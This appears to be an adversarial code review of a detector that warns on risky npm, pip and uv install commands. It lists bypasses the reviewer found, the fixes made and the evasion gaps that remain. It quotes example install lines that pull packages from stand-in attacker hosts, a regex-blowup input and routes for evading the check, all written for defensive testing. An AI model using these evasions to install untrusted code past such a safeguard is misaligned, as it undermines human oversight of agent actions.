---
review: adversarial
reviewer: egm-design
doc: docs/designs/2026-12-03-risky-install-check.md
doc_sha256: 6677b9350abba534e88f69e2714d842230e4475c513bae158eac35c1e9b138db
reviewer_run: abe223986d5b3fe49
verdict: GO
blockers: 0
---

# Adversarial review (Goldfish, doc + linked code)

Read: the design doc, the feature-spec standard, `scripts/risky-install-check.js`, `tests/risky-install-check.test.js`, `scripts/gates-engine.js` lines 6370-6435. No shell; reasoning from the code.

**Blockers:** none. The wiring sits inside a try/catch and only pushes advisories, so the check cannot deny a call or crash the hook.

## Major

1. **Strip step lets real sources through.** `\s-[if]` with the `i` flag also strips the argument after `-I`, `-f`, `-F`: `pip install -I git+https://...`, `npm i -f github:attacker/repo`, `npm i -f https://evil/x.tgz` are silent. `--find-links https://attacker/` is a package source but is stripped and not judged. **Resolved:** short `-i`/`-f` are stripped only after a pip or uv word and case-sensitively; `--find-links`/`-f` with a URL is now `custom-registry`. Tests added for each example.
2. **Unbounded repeats** (`[\w./-]+`, `\S+`, `(?:-[\w-]+\s+)*`): estimated ~10^8 steps on `'npm i '.repeat(50) + 'a'.repeat(19700)`. **Resolved:** the archive-path token is gone (local archives are a non-goal now), every repeat is bounded (`{1,500}`, `{0,160}`, `{0,300}`), and that exact string plus three other hostile inputs are in the timing test (under 200 ms each).
3. **`sudo` with value-taking flags is silent** (`sudo -u root npm install -g x`, `sudo python3 -m pip install x`, `sudo env PATH=$PATH npm i -g x`, `sudo /usr/bin/pip install x`). **Resolved:** `sudo` then any text within 160 characters of the same segment, then an install; all four are tests.
4. **Install-verb gaps** (npm aliases `isntall`, `in`; `pip3.12`; runners `npx github:`, `pnpm dlx`, `bunx`, `uvx --from git+`, `uv tool install`, `pipx run`). **Resolved:** all added to the verb list; tests for `isntall`, `pip3.12`, `python3 -m pip`, `npx github:`, `uvx --from git+`.
5. **Other registry routes** (`--@acme:registry=`, the npm and pip registry environment variables set inline, `uv add --index`, `yarn config set npmRegistryServer`). **Resolved:** all added to `custom-registry`, with tests.
6. **False positive on `--proxy http://...`**. **Resolved:** proxy, cert and cache option values are stripped before `from-url`; tests for npm and pip proxies stay quiet.
7. **No evasion section.** **Resolved:** new "Known gaps (evasion)" section: config files written then a normal install, exported variables, the unread middle of very long commands, shell indirection, unmapped tool names.

## Nits

- `npm config set registry https://registry.npmjs.org/` warned. **Resolved:** default values are allowed there too.
- `--trusted-host` only after `pip`; uv `--allow-insecure-host` silent. **Resolved:** pip/pipx/uv words, both flags.
- Local wheel `./dist/x.whl` warned. **Resolved:** local archives are a non-goal; test stays quiet.
- `--unsafe-perm=false` warned. **Resolved.**
- `exec_command`, `local_shell` tool names. **Accepted:** listed under Known gaps.
- `--registry` strip had no leading `\s`. **Resolved:** strip options require leading whitespace.
- Quoted default registry warned. **Resolved:** an optional quote before the default URL; test added.

Verdict: GO
